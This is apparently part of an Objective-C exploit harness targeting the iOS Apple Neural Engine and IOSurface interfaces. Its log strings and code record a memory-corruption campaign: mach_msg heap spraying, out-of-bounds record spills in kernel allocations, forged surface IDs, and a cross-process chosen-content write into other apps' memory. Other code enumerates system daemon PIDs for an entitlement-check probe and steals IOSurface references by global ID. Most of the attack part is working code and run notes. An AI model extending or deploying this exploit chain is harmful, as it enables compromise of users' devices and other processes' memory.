        [out appendFormat:@"  [v78] candidate sid=%u REJECTED after the stillness window: %@ — not armed\n",
            sid, why];
        return;
    }
    BOOL still = gotB && memcmp(snapA, snapB, sizeof snapA) == 0;
    [out appendFormat:@"  [v78] candidate sid=%u size=%zu %@ (useCount %u→%u)\n",
        sid, sz, still ? @"STABLE — target picked" : @"moving — skipped", ucA, ucB];
    if (still) {
        g_foreignOutSid = sid;
        g_foreignUsePre = ucB;
        memcpy(g_foreignSnap, snapB, sizeof(g_foreignSnap));
        g_foreignSnapValid = 1;
        g_targetKind = kind2;
    }
}
+ (NSString *)tap {
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"=== p044 session %@ BUILD %@ ===\n",
        LabLocalMilitaryNow(), P044_BUILD];
    [LabDeviceProfile beginHuntGroom];
    [out appendString:[LabDeviceProfile gameModeLine]];
    [out appendString:@"GAME_MODE groom: LSSupports+GCSupports+category=games. Quiets CoreML/Photos/Siri 0x820 noise, IOGPU exclusivity, jetsam shield, notification deferral. Same 0x820 primitive. Do not remaining-fire 254. Occupancy stays occupancy until a live 0x820 neighbor converts.\n"];
    [out appendString:@"CoreML staging + mach_msg spray + _ANEClient request fire.\n"];
    [out appendString:@"Uses bundled model/ MIL dir (addchain-191: on-device ANECCompile in PHASE 3b) or override .mlmodelc + _ANERequest built from OUR surfaces.\n"];
    [out appendFormat:@"v49 desc-tile: same _ANEClient fire; TAIL 8 port-kind victims carry 8 port descs (descs 3..8 sit in the ANE record tile at body+0x1c..0x64); non-tail port-kind = 2-desc v48.1 control. NEON=%u PORT_VICTIM_EVERY=%u HOLE_MODE=%d.\n",
        (unsigned)NEON_WITNESS_COUNT, (unsigned)PORT_VICTIM_EVERY, P044_HOLE_MODE];
    [out appendString:@"v50 consume-forge: B predict launches t-1ms so B's mapRequest object takes the freelist top and A's fire takes the hole BELOW it - A's fill lands INSIDE B's live prewire table (entries 6..68 = our sids). Signals: yBc != yB1 (B read our staged 16KB surfaces), B mid-prewire error, or B wedge. Plus: out_entry scan for A's OUTPUT record (sym 0xfe @body+0x444; the type-2 loop's flags word differs from [1][1], v49's scan was blind to it) and a raw body+0x430 tail dump on every hit.\n"];
    [out appendString:@"v51 foreign-census: v50 double-tap proved the fill, the OUTPUT entry shape ({outSid,0,1,2} at body+0x444 — scan now matches it), and that CoreML-B never re-prewires (cached program, yBc dead t=0.00s). New PHASE 3c.5: IOSurfaceLookup(1..1200) with NO size filter — if foreign-process surfaces resolve by global id, the OUTPUT-SID lane opens with no race and no clobber (request output sid = foreign surface -> ANE writes the inference result into their memory). MemoryMapRequest_gated consumer validates sid->IOSurface, size vs expected, symbol vs model counts — foreign>0 means those validations are the only gate.\n"];
    [out appendString:@"v52 foreign-out: v51 census ANSWERED IT — 383 foreign surfaces resolve by global id, ALL exactly 16384 B (= A's expected output size, size validation passes). The request's OUTPUT is now bound to the first foreign census hit: consumer resolves it, maps it, and if inference runs the ANE writes the result into THEIR memory. Oracles: pre/post content diff on the foreign surface (PHASE 6f) + IOSurfaceGetUseCount pre/post (mapping evidence even if the 254-in reject kills inference). Spilled out-entry now carries the FOREIGN sid. Consumer confirmed reading sids from the ENTRY ARRAY (note 120 s8) — the out-entry in any spill is the foreign sid verbatim.\n"];
    [out appendString:@"v53 foreign-out-armed: v52 runs 2-3 exposed an ORDERING BUG — the census sat AFTER the request build, so g_foreignOutSid was 0 at bind time and the lane never armed (out-entry sid = own output = lastInput+1, foreign target untouched; run 1 panicked at the KNOWN fill pc 0x874c1fc, caller 0xa5f74d4, x26=0xc0, slide 0x22ab4000 — same GZAlloc signature as note 117). v53 moves the census to PHASE 3a.5 BEFORE the build: pre-creation, every hit is genuinely foreign. Watch for [v53] OUTPUT-SID LANE ARMED in PHASE 3c and validate=%d — validate=1 with a foreign output would mean ownership is NOT checked userland-side.\n"];
    [out appendString:@"v54 qos2: single variable — compile+load qos 0x15→2 (PoC parity). Three taps: status=0x2 statusType=0x9 IDENTICAL to v53 → qos CLOSED. Foreign sid spilled in out-entry n=4 (167/171/170), ARMED lane, validate=1, no panic; runs 2+3 shared programHandle 0x6c241723 (same boot, cache-key deterministic). v55 = full PoC transport: MIL bundle (model/ dir), key XVRC27/mach_msg_min/model.anehash, cacheID nil, MIL opts dict. v55a = PoC-parity resolver (flat bundle-root candidate) + explicitFolders so model/ ships as a dir.\n"];
    [out appendString:@"v56 smallgeo+lane+stillness (notes 126/127): panic pack proved CheckandPrewire marshals into a FIXED 192-record kalloc.3072 object — 255-entry requests spill records 192+ ([sid][flag][1][1], flag 0xc0..0xfe sequential); the Oct-6 20:28 abort was entry #193 str'ing past a page-terminating element (x25+0xC00==far), and 3 MAF panics dumped the same record stream in kalloc.3072/1536/32. So 0xe00002c2 = kIOReturnBadArgument is the arg check, not budget. v56: REQ_IN_BYTES 602112→0x4000 (size-validation vs arg-check test), MIL handle==0 retries the mlmodelc URL + v54 transport so the direct lane arms, and the census target is stillness-checked (1.2 s re-diff — movers are own CoreML/Siri staging, the 6f false positive). Sid-band re-read: census 'foreign' band = OUR OWN staging surfaces; output-sid lane story closed.\n"];
    [out appendString:@"v57 sidreval (note 129 risk + 130 plan): staged sids 161..878 overlap the census band 162–610, and the out target is picked PRE-CREATION — if the picked surface dies before the build, a NEW surface (ours or system) inherits its sid and the lane silently writes OUR memory. v57 re-validates the lane AFTER all surfaces are created: resolved object must not CFEqual any of our staged surfaces, size must still be 0x4000, and the pre-fire snapshot + useCount are re-taken at arm time so the pre/post diff measures only the fire. Look for [v57] OUTPUT-SID LANE ARMED (clean) vs [v57] SID ALIAS (dropped — census target was recycled). Also next run: capture the KERNEL log during the fire — 'MemoryMapRequest for 255 buffers, result: 0xe00002c2' printing for OUR request decides marshaling-count vs sid-validation as the 0x2/0x9 reject (note 130).\n"];
    [out appendString:@"v58/v70 REQ_IN: Documents/p044_req_in.txt is INPUT count N (consumed). Table records = N+1 output. N=191 in-bounds; N=192 = 1-record OOB at neighbor+0; N=193 = 2-record OOB. Do not use (N-192) as spill — that ignored the output record (note 175).\n"];
    [out appendString:@"v62 closed-loop scaffold (note 161 follow-up): three new app-Documents files, ALL consumed on read — (1) p044_target.txt = decimal IOSurfaceGetID of the surface that receives the ANE output (LC-guest loop: guest writes its own GetID here); (2) p044_fill.txt = hex u16 fp16 tile (e.g. 4141) — every A input is tile-filled so the min model's output = exactly this u16 at the target base (CHOSEN content); (3) forensics sidecars now written automatically: p044_census_<sid>.bin (full 16384 B of each 0x4000 foreign hit, cap 12) + p044_target_pre.bin (file-target pre-fire full dump). New round-trip diagnostics: [for] lines now log rt=GetID(lookup(arg)) — the 128-fire 310→312535552 anomaly gets settled this tap; if the file target's round-trip is broken the lane DROPS (no honest aim). GUEST-LOOP PROTOCOL (single binary, two installs): GUEST install — push p044_guest.txt to ITS Documents, tap once = GUEST HOLD (surface tiled 0x4B1D created + held; sid in log; keep app background-alive); pull that sid, push as p044_target.txt into the STANDALONE app along with p044_fill.txt=<different tile e.g. 5eaf> + p044_req_in.txt=127 + p044_model.txt=<min model>, tap standalone = the fire; STANDALONE evidence: p044_target_pre.bin must show the guest's magic tile at that sid (round-trip gate must pass); GUEST observe — tap the guest again with p044_guest.txt: p044_guest_after.bin + base u16 != pre-tile at base with rest still uniform = CROSS-PROCESS CHOSEN-CONTENT WRITE proven.\n"];
    [out appendString:@"v63 copyout chosen-write (note 163 ladder #2): bundled XVRC27_127in_copyout — output[i] = input_i's fp16 tile VERBATIM (127 identity ops -> concat, spec-7 fp16 output). Set Documents/p044_model.txt=XVRC27_127in_copyout + p044_req_in.txt=127 + p044_target.txt=<sid>, and p044_fill.txt as a COMMA LIST of up to 127 hex u16 tiles (e.g. 4141,4242,4343,...) => the ANE DMAs the chosen pattern (up to 254 B, tiled to 512 B) into the target surface base. Single fill value => uniform 512 B. This is the chosen-content MULTI-BYTE write the consumer's cold-path (no ownership check, note 163) delivers into any resolvable sid. RE proof: prewire 0x874c070 marshals [sid][flag][1][1] w/o bounds check (>192 = 43748 OOB); consumer 0x874c7f4 gates >128 records + plane count/size/circularBuffer, cold-path IOSurface lookup 0x9867f18 has NO per-request ownership check — gated only by the systemwide global-insecure-lookup flag.\n"];
    [out appendString:@"v60 passthrough (Oct-12 20:23): XVRC27_254in_passthrough — same fire, same OUTPUT-SID lane, same census/stillness/out-entry scan; ONLY the model changes (addchain -> passthrough). The 23F77 reject (status=0x2 statusType=0x9 Program Inference error) + the rig's pred=FAILED (accepted, only the 2-byte 0x6a58 header landed) are split by this run: program-complexity cause -> ACCEPTED here (fill + foreign write in ONE fire on 23F77); input-count cause -> rejected again (next vehicle = B model 127in + 1out = 128 records, NO overflow, inference proven to complete on 23F77 y=613 — the foreign OUTPUT sid rides the in-bounds OUTPUT record through the size/symbol gates). Oracles: foreign full-surface pre/post diff + useCount + OUR input fill pattern (0x41..0x50 words) in the foreign surface = OUR content in THEIR memory + sidecar p044_outdump.bin.\n"];
    [out appendString:@"v49 outcome (09:41): BAR HALF ONE PASSED - 62 forged sids {870..931, 0xc0..0xfd} received back from a LIVE port-kind victim at body+0x64..0x434 = exactly the tile end. Fill starts at victim body+0x64; desc-region forge (copyout reject) is the same landing 0x48 earlier. Field-window math (note 118 s3): type==0 never forms from {sid,0xcN,1,1}; desc conversion needs a different record pattern - the consume path is the door.\n"];
    [out appendString:@"Oct-2 panic pack: record area = dedicated kalloc.3072 (192x16); GZAlloc guard abort (pc=+0x18C store) and modified-after-free are the two freed-lane failure modes. Hole lane CLOSED.\n"];
    [out appendString:@"Run#1 proof: raw IOConnect conn CLOSED (handle binds to sharedConnection; sel0 kr=0x5, sel2 0xe00002c2).\n"];
    [out appendString:@"Landing lane: HOLE_MODE=0 live 0x820 kmsg (v73). Hole punch CLOSED. Guest Direct-B overlap CLOSED (v72 err=0).\n"];
    [out appendString:@"v73 0x820 spray: inline+port-kind msgh_size=0x7FC → kdata=0x820 (P034 class / pack 40). Was PAYLOAD 0xb80 → kdata 0xbbc. Default REQ_IN=192 is 1-record OOB (no HouseArrest): spilled record is OUTPUT {outSid,0,1,2} at neighbor+0 (out_entry occupancy; 0xcN fingerprint needs N>=193). Write Documents/p044_req_in.txt=191 for in-bounds. Do not remaining-fire 254. kalloc_type may still sequester kmsg vs ANE IOMallocType. Occupancy HIT is a 3072 store. NOT conversion. NOT hasKread. AfterKread HOLD.\n"];
    [out appendString:@"record_forge: forge_seen>0 = spilled body carries client-chosen sids (bar half one).\n\n"];

    pthread_mutex_lock(&g_evLock);
    g_evCount = 0;
    g_evTotal = 0;
    memset(g_events, 0, sizeof(g_events));
    pthread_mutex_unlock(&g_evLock);
    cls_reset();
    p044ReqInOverride = 0;
    g_modelNameOverride = nil;
    p044UseDaemonLoad = 0;

    /* v58 REQ_IN sweep loader: p044_req_in.txt with a single "N" line
       overrides the 191-input default for THIS tap only (deleted on read —
       each file write is one deliberate fire; the sweep never persists
       across force-quits). v60 FIX: /var/mobile/Documents is NOT
       app-readable (same sandbox bug class as the v59 sidecar) — the flag
       now lives in the app-container Documents dir the p044 log + sidecar
       use. Write via SSH into the app container:
       .../Data/Application/&lt;UUID&gt;/Documents/p044_req_in.txt */
    {
        NSString *sweepDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *sweepPath = [sweepDocs stringByAppendingPathComponent:@"p044_req_in.txt"];
        NSString *s = [NSString stringWithContentsOfFile:sweepPath
                                                encoding:NSUTF8StringEncoding error:NULL];
        if (s) {
            NSCharacterSet *nonDigits = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
            NSString *digits = [[s componentsSeparatedByCharactersInSet:nonDigits]
                                  componentsJoinedByString:@""];
            uint32_t n = (uint32_t)digits.integerValue;
            if (n >= 2 && n <= 4096) {
                p044ReqInOverride = n;
                [out appendFormat:@"  [v58] REQ_IN OVERRIDE=%u (from app Documents/p044_req_in.txt; file consumed)\n", n];
            } else {
                [out appendFormat:@"  [v58] p044_req_in.txt present but N=%u out of range 2..4096 — default %u kept\n",
                 n, P044_REQ_IN];
            }
            unlink(sweepPath.fileSystemRepresentation);
        } else {
            uint32_t learned = [LabLearn aneReqIn];
            if (learned >= 2) {
                p044ReqInOverride = learned;
                [out appendFormat:@"  [sku-model] REQ_IN=%u (LabLearn/SKU/bandit; file override wins). Hunt 23F77 default is 192 1-record OOB; 12 mini 21D50 is 127 in-bounds.\n",
                 learned];
            } else {
                [out appendFormat:@"  [v73] REQ_IN default=%u (1-record OOB). Documents/p044_req_in.txt ABSENT — HouseArrest not required. Write 191 for in-bounds.\n",
                 P044_REQ_IN];
            }
        }
    }
    /* v75 Stage-B procIdx override: same consumed-file protocol as req_in.
       Write DECIMAL procedureIndex into app Documents/p044_proc_idx.txt.
       Note 226: the ANE program-setup path runs the ane.* entitlement checks
       against a task found by a request-supplied pid — setting the override
       to com.apple.aned's pid (kern.proc) tests whether the procIdx field
       reaches that pid (log the kernel syslog for [ERROR]/entitlement lines). */
    {
        NSString *sweepDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *sweepPath = [sweepDocs stringByAppendingPathComponent:@"p044_proc_idx.txt"];
        NSString *s = [NSString stringWithContentsOfFile:sweepPath
                                                encoding:NSUTF8StringEncoding error:NULL];
        if (s) {
            NSCharacterSet *nonDigits = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
            NSString *digits = [[s componentsSeparatedByCharactersInSet:nonDigits]
                                  componentsJoinedByString:@""];
            uint32_t n = (uint32_t)digits.integerValue;
            if (n > 0 && n <= 100000) {
                p044ProcIdxOverride = n;
                [out appendFormat:@"  [v75] PROC_IDX OVERRIDE=%u Stage-B probe ARMED (aned pid? from p044_proc_idx.txt; consumed)\n", n];
            } else {
                [out appendFormat:@"  [v75] p044_proc_idx.txt present but N=%u out of range — procIdx 0 kept\n", n];
            }
            unlink(sweepPath.fileSystemRepresentation);
        } else {
            /* v75b auto-enumerate: pids rotate every boot — find the ANE
               daemon ourselves. libproc from an app-sandboxed process:
               proc_listallpids + proc_name. If proc_name is sandbox-nulled
               the fire itself is still the test with whatever we can arm. */
            int nAll = proc_listallpids(NULL, 0);
            if (nAll > 0) {
                pid_t *pids = calloc((size_t)nAll, sizeof(pid_t));
                int got = proc_listallpids(pids, nAll * (int)sizeof(pid_t));
                BOOL armedAuto = NO;
                for (int i = 0; i < got; i++) {
                    char nm[64] = {0};
                    if (proc_name(pids[i], nm, sizeof(nm)) <= 0) continue;
                    if (strcmp(nm, "aned") == 0 || strncmp(nm, "aned", 4) == 0) {
                        p044ProcIdxOverride = (uint32_t)pids[i];
                        armedAuto = YES;
                        [out appendFormat:@"  [v75b] AUTO-ARM: procIdx=%d (proc='%s')\n", pids[i], nm];
                        break;
                    }
                }
                free(pids);
                if (!armedAuto)
                    [out appendString:@"  [v75b] proc census ran; no aned-class name resolved. procIdx stays 0.\n"];
            } else {
                [out appendString:@"  [v75b] proc_listallpids unavailable; procIdx stays 0.\n"];
            }
        }
    }

    /* v75c loadModel door: Documents/p044_load_model.txt (any content) =
       route the load through the daemon path (loadModel:) for THIS tap. */
    {
        NSString *sweepDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *doorPath = [sweepDocs stringByAppendingPathComponent:@"p044_load_model.txt"];
        if ([[NSFileManager defaultManager] fileExistsAtPath:doorPath]) {
            unlink(doorPath.fileSystemRepresentation);
            p044UseDaemonLoad = 1;
            [out appendString:@"  [v75c] DAEMON LOAD ARMED (p044_load_model.txt; consumed) — loadSel=loadModel:options:qos:error: (XPC aned, kernel pid=aned)\n"];
        }
    }

    /* v75d cache census (old-agent claim RETEST, notes 55/58/P046 said
       "DataVault not app-listable" on 2026-09-11 — verify on 23F77 today,
       pure-read, always-on): try NSFileManager list on the aned cache root
       and on OUR-cacheID-pattern paths. No unlink, no write. If the subpath
       list SUCCEEDS the claim was wrong and the compiled hwx = readable
       input for the weightBufs patch vehicle. */
    {
        NSString *sweepDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        (void)sweepDocs;
        NSFileManager *fm = [NSFileManager defaultManager];
        const char *probe[] = {
            "/var/mobile/Library/Caches/com.apple.aned",
            "/var/mobile/Library/Caches/com.apple.aned/23F77",
            "/var/mobile/Library/Caches/com.apple.aned/23F77/ModelAssetsCache",
            NULL };
        for (int i = 0; probe[i]; i++) {
            NSError *e = nil;
            NSArray *sub = [fm subpathsOfDirectoryAtPath:@(probe[i]) error:&e];
            if (sub) {
                [out appendFormat:@"  [v75d] LISTABLE %s -> %lu entries (claim WRONG — hwx may be readable)\n",
                    probe[i], (unsigned long)sub.count];
                for (NSString *s2 in sub) {
                    if ([s2 containsString:@"hwx"] || [s2 containsString:@"ma6x9x"])
                        [out appendFormat:@"    [v75d]   %@\n", s2];
                }
            } else {
                [out appendFormat:@"  [v75d] %s denied: %@ (%ld)\n",
                    probe[i], e.domain ?: @"?", (long)e.code];
            }
        }
    }

    /* v62 TARGET loader: app Documents/p044_target.txt, one decimal line =
       the IOSurfaceGetID of the surface to receive the ANE output (the
       LC-guest closed loop writes its own GetID here; we pull the file via
       house_arrest). Consumed on read. Range 1..0xfffffffe. */
    {
        NSString *tgtDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *tgtPath = [tgtDocs stringByAppendingPathComponent:@"p044_target.txt"];
        NSString *s = [NSString stringWithContentsOfFile:tgtPath
                                                encoding:NSUTF8StringEncoding error:NULL];
        if (s) {
            NSCharacterSet *nonDigits = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
            NSString *digits = [[s componentsSeparatedByCharactersInSet:nonDigits]
                                  componentsJoinedByString:@""];
            uint32_t t = (uint32_t)strtoul(digits.UTF8String, NULL, 10);
            if (t >= 1) {
                p044TargetSidOverride = t;
                [out appendFormat:@"  [v62] TARGET OVERRIDE=%u (from app Documents/p044_target.txt; file consumed — LC-guest loop)\n", t];
            } else {
                [out appendString:@"  [v62] p044_target.txt present but no usable id — census pick kept\n"];
            }
            unlink(tgtPath.fileSystemRepresentation);
        }
    }

    /* v62 FILL-TILE loader: app Documents/p044_fill.txt, one hex u16 = the
       fp16 tile (e.g. "4141" or "0x4141"). Every staged A input surface is
       re-filled with this 2-byte tile (LE) after create — uniform tile T
       makes the min model's output = exactly T at the target base. Chosen
       CONTENT for the sid-write. Consumed on read. */
    {
        NSString *flDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *flPath = [flDocs stringByAppendingPathComponent:@"p044_fill.txt"];
        NSString *s = [NSString stringWithContentsOfFile:flPath
                                                encoding:NSUTF8StringEncoding error:NULL];
        if (s) {
            /* v63: comma list of hex u16 tiles => per-input pattern (copyout
               model writes the chosen pattern). Single value => uniform. */
            NSArray *parts = [s componentsSeparatedByString:@","];
            if (parts.count > 1) {
                int cnt = 0;
                for (NSString *p in parts) {
                    if (cnt >= 127) break;
                    NSString *h = [[p componentsSeparatedByCharactersInSet:
                        [[NSCharacterSet alphanumericCharacterSet] invertedSet]]
                        componentsJoinedByString:@""];
                    if ([h.lowercaseString hasPrefix:@"0x"]) h = [h substringFromIndex:2];
                    if (h.length < 1 || h.length > 4) continue;
                    uint32_t v = (uint32_t)strtoul(h.UTF8String, NULL, 16);
                    if (v > 0xffff) continue;
                    p044FillPattern[cnt++] = (uint16_t)v;
                }
                if (cnt > 0) {
                    p044FillPatternCount = cnt;
                    p044FillTileValid = 1; /* engage the fill path */
                    p044FillTile = p044FillPattern[0];
                    [out appendFormat:@"  [v63] FILL PATTERN=%d tiles (first=0x%04x; copyout writes chosen %d-byte pattern)\n",
                        cnt, p044FillPattern[0], cnt * 2];
                } else {
                    [out appendString:@"  [v63] p044_fill.txt comma list had no usable u16 — default fill kept\n"];
                }
            } else {
            NSString *hex = [[s componentsSeparatedByCharactersInSet:
                [[NSCharacterSet alphanumericCharacterSet] invertedSet]]
                componentsJoinedByString:@""];
            if ([hex.lowercaseString hasPrefix:@"0x"]) hex = [hex substringFromIndex:2];
            uint32_t v = (uint32_t)strtoul(hex.UTF8String, NULL, 16);
            if (hex.length >= 1 && hex.length <= 4 && v <= 0xffff) {
                p044FillTile = (uint16_t)v;
                p044FillTileValid = 1;
                [out appendFormat:@"  [v62] FILL TILE=0x%04x (from app Documents/p044_fill.txt; file consumed — chosen fp16 output)\n", p044FillTile];
            } else {
                [out appendString:@"  [v62] p044_fill.txt present but not a u16 hex tile — default 0x41..0x50 fill kept\n"];
            }
            }
            unlink(flPath.fileSystemRepresentation);
        }
    }

    /* v62 GUEST-HOLD mode: Documents/p044_guest.txt present = this install
       acts as the LC-gUEST of the closed loop (same IPA, second install).
       HOLD tap (1st): consume file; create ONE 0x4000 surface, tile it with
       the FILL tile (p044_fill.txt, default 0x4B1D), hold it in g_guestHold
       (NOT g_surfs — cleanup must not release it), log GUEST HOLD SID, dump
       p044_guest_pre.bin, early-return. Keep the app backgrounded.
       OBSERVE tap (2nd, same process): read-only dump -> p044_guest_after.bin,
       base u16 vs tile, uniformity check, release. If the process died in
       between, g_guestHold is NULL -> fresh hold (log says so). */
    {
        NSString *gDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *gPath = [gDocs stringByAppendingPathComponent:@"p044_guest.txt"];
        NSString *gs = [NSString stringWithContentsOfFile:gPath
                                                 encoding:NSUTF8StringEncoding error:NULL];
        if (gs) {
            unlink(gPath.fileSystemRepresentation);
            /* v62 fix: this block runs BEFORE PHASE 3a — resolve the IOSurface
               dlsym pointers here, or the first-tap HOLD create fails with
               all-NULL function pointers ("hold surface create failed").
               Idempotent: no-op once PHASE 3a (or a prior tap) resolved them. */
            p044_surface_syms(out);
            if (g_guestHold) {
                uint16_t tile = g_guestHoldTile;
                [out appendFormat:@"\n=== v62 GUEST OBSERVE: held sid=%u pre-tile=0x%04x ===\n",
                    g_guestHoldSid, tile];
                if (p044_sfLock(g_guestHold, 1, NULL) == 0) {
                    uint8_t *b = (uint8_t *)p044_sfBase(g_guestHold);
                    if (b) {
                        p044_write_bin(@"p044_guest_after.bin", b, P044_REQ_OUT_BYTES);
                        uint16_t w0 = (uint16_t)(b[0] | (b[1] << 8));
                        [out appendFormat:@"  base u16=0x%04x (pre tile 0x%04x) bytes0..7=%02x %02x %02x %02x %02x %02x %02x %02x\n",
                            w0, tile, b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]];
                        int uniform = 1;
                        for (size_t o = 2; o + 1 < P044_REQ_OUT_BYTES && uniform; o += 2)
                            if (b[o] != (uint8_t)(tile & 0xff) || b[o + 1] != (uint8_t)(tile >> 8))
                                uniform = 0;
                        [out appendFormat:@"  rest-of-surface still uniform-tile=%@ (base-only change = the 2-byte min write signature)\n",
                            uniform ? @"YES" : @"NO"];
                        g_guestPreValid = 1;
                    }
                    p044_sfUnlock(g_guestHold, 1, NULL);
                } else {
                    [out appendString:@"  held surface lock FAILED — surface dead?\n"];
                }
                P044_RELEASE(g_guestHold);
                g_guestHold = NULL; g_guestHoldSid = 0;
                /* v66: the observe tap is the end of the round — stop the
                   background audio and release the ANE lane objects that
                   cleanup kept alive for the hold. */
                p044_guest_audio_stop(out);
                if (g_guestHoldANE) {
                    g_aneReq = nil;
                    g_aneClient = nil;
                    g_aneModelObj = nil;
                    g_aneModelOk = 0;
                    g_aneReqOk = 0;
                    g_guestHoldANE = 0;
                    [out appendString:@"  [v76] ANE lane released (hold observed; process may suspend again)\n"];
                }
                p044_write_log(out);
                return out;
            }
            /* v64 guest ANE-hold: p044_guest.txt = "ane" => do NOT early-
               return. The FULL pipeline runs below (guest's own fire,
               default or file-driven) so the consumer MAPS the request
               OUTPUT surface; the census lane is intentionally NOT armed
               (see 3a.5 discard) so the OUTPUT surface is OUR OWN; cleanup
               steals it into g_guestHold instead of releasing it. Plain
               tile value (e.g. 4b1d) = round-1 boundary control, unchanged. */
            NSString *gmode = [[gs lowercaseString] stringByTrimmingCharactersInSet:
                [NSCharacterSet whitespaceAndNewlineCharacterSet]];
            if ([gmode hasPrefix:@"directb"] || [gmode isEqualToString:@"bloop"]) {
                [out appendString:@"\n=== v72 GUEST DIRECT-B LOOP ===\n"];
                [out appendString:@"  128-record in-bounds Direct evaluate, tight loop 90s. MemoryMap consumes each fire. Switch to STANDALONE and tap P044 (REQ_IN=192) WHILE this loop runs. One process cannot overlap two evaluates on sharedConnection.\n"];
                p044_guest_audio_start(out);
                Class Client = NSClassFromString(@"_ANEClient");
                if (Client && !g_aneClient) {
                    g_aneClient = ((id (*)(id, SEL))objc_msgSend)(Client, NSSelectorFromString(@"sharedConnection"));
                }
                if (!p044_ane_load_b(out) || !p044_ane_build_request_b(out)) {
                    [out appendString:@"  [v72] Direct B not armed — loop aborted\n"];
                    p044_guest_audio_stop(out);
                    p044_write_log(out);
                    return out;
                }
                NSDate *tEnd = [NSDate dateWithTimeIntervalSinceNow:P044_GUEST_BLOOP_SEC];
                uint32_t n = 0, nOk = 0, nErr = 0;
                double tMin = 1e9, tMax = 0, tSum = 0;
                [out appendFormat:@"  [v72] LOOP OPEN %.0fs — tap STANDALONE P044 NOW (REQ_IN=192)\n",
                    P044_GUEST_BLOOP_SEC];
                p044_write_log(out);
                while ([[NSDate date] compare:tEnd] == NSOrderedAscending) {
                    NSMutableString *one = [NSMutableString string];
                    NSDate *t0 = [NSDate date];
                    int rc = p044_ane_client_fire_b(one);
                    double t = -[t0 timeIntervalSinceNow];
                    n++;
                    if (rc == 1) nOk++; else nErr++;
                    if (t < tMin) tMin = t;
                    if (t > tMax) tMax = t;
                    tSum += t;
                    if ((n % 50u) == 0 || rc != 1) {
                        [out appendFormat:@"  [v72] n=%u ok=%u err=%u last_rc=%d last_t=%.4fs\n",
                            n, nOk, nErr, rc, t];
                        if (rc != 1) [out appendString:one];
                        p044_write_log(out);
                    }
                }
                [out appendFormat:@"\n=== v72 GUEST DIRECT-B LOOP CLOSED n=%u ok=%u err=%u t=%.4f..%.4f mean=%.4fs ===\n",
                    n, nOk, nErr, (n ? tMin : 0), tMax, n ? tSum / n : 0];
                [out appendString:@"  Honesty: this loop is the consume-side table factory. Conversion still needs A's 16B in a live B table. hasKread=NO.\n"];
                p044_guest_audio_stop(out);
                g_aneBReq = nil;
                g_aneBModel = nil;
                g_aneClient = nil;
                g_aneBOk = 0;
                g_aneBReqOk = 0;
                p044_write_log(out);
                return out;
            }
            if ([gmode hasPrefix:@"ane"]) {
                g_guestHoldANE = 1;
                [out appendString:@"  [v64] GUEST ANE-HOLD MODE: full fire runs this tap (~2 min). The request OUTPUT surface — consumer-mapped by the ANE — is HELD at cleanup instead of released; its sid prints at the END of this log. Keep the app alive; do not force-quit.\n"];
                /* v68: arm the engine NOW, while foregrounded, so the IO
                   callback is already running before the user backgrounds. */
                p044_guest_audio_start(out);
            } else if ([gmode hasPrefix:@"census"]) {
                /* v65 census-hold (note 168): hold an ANED-CLASS surface —
                   a steal of an IOSurfaceLookup reference. Round 1 (plain,
                   sid 160) + round 2 (consumer-mapped OUTPUT, sid 670)
                   proved app-created surfaces resolve ONLY from the owner
                   task; the census band (aned/Espresso staging) resolves
                   from ANY task — so the STANDALONE's fire can bind its
                   OUTPUT record to this sid and the ANE DMAs the chosen
                   pattern into memory THIS process holds a live mapping
                   of = cross-process VISIBILITY of a chosen-content write.
                   Quick tap: mini-census (0x4000 filter — the consumer's
                   size validation requires the OUTPUT target to be
                   0x4000) + 1.2 s stillness + hold + pre-dump + return. */
                if (!p044_sfLookup) {
                    [out appendString:@"  [v65 GUEST] IOSurfaceLookup dlsym missing — census-hold failed\n"];
                    p044_write_log(out);
                    return out;
                }
                enum { V65_MAXC = 64 };
                uint32_t cand[V65_MAXC];
                int nc = 0;
                for (uint32_t sid = 1; sid <= 1200 && nc < V65_MAXC; sid++) {
                    CFTypeRef f = p044_sfLookup(sid);
                    if (!f) continue;
                    size_t sz = p044_sfAllocSz ? p044_sfAllocSz(f) : 0;
                    if (sz == P044_REQ_OUT_BYTES)
                        cand[nc++] = sid;
                    P044_RELEASE(f);
                }
                [out appendFormat:@"  [v65] census-hold scan: %d candidate 0x%zx surfaces\n",
                    nc, (size_t)P044_REQ_OUT_BYTES];
                CFTypeRef held = NULL;
                uint32_t heldSid = 0;
                for (int k = 0; k < nc && !held; k++) {
                    uint32_t sid = cand[k];
                    CFTypeRef f = p044_sfLookup(sid);
                    if (!f) continue;
                    uint8_t a8[8], b8[8];
                    int gotA = 0, gotB = 0;
                    if (p044_sfLock(f, 1, NULL) == 0) {
                        uint8_t *b = (uint8_t *)p044_sfBase(f);
                        if (b) { memcpy(a8, b, 8); gotA = 1; }
                        p044_sfUnlock(f, 1, NULL);
                    }
                    P044_RELEASE(f);
                    if (!gotA) continue;
                    [NSThread sleepForTimeInterval:1.2];
                    f = p044_sfLookup(sid);
                    if (!f) continue;
                    if (p044_sfLock(f, 1, NULL) == 0) {
                        uint8_t *b = (uint8_t *)p044_sfBase(f);
                        if (b) { memcpy(b8, b, 8); gotB = 1; }
                        p044_sfUnlock(f, 1, NULL);
                    }
                    if (gotB && memcmp(a8, b8, 8) == 0) {
                        held = f; /* STEAL this lookup reference into the hold */
                        heldSid = sid;
                        [out appendFormat:@"  [v65] stillness sid=%u STABLE — held (CFRetain of lookup)\n", sid];
                    } else {
                        P044_RELEASE(f);
                        [out appendFormat:@"  [v65] stillness sid=%u moving — skipped\n", sid];
                    }
                }
                if (!held) {
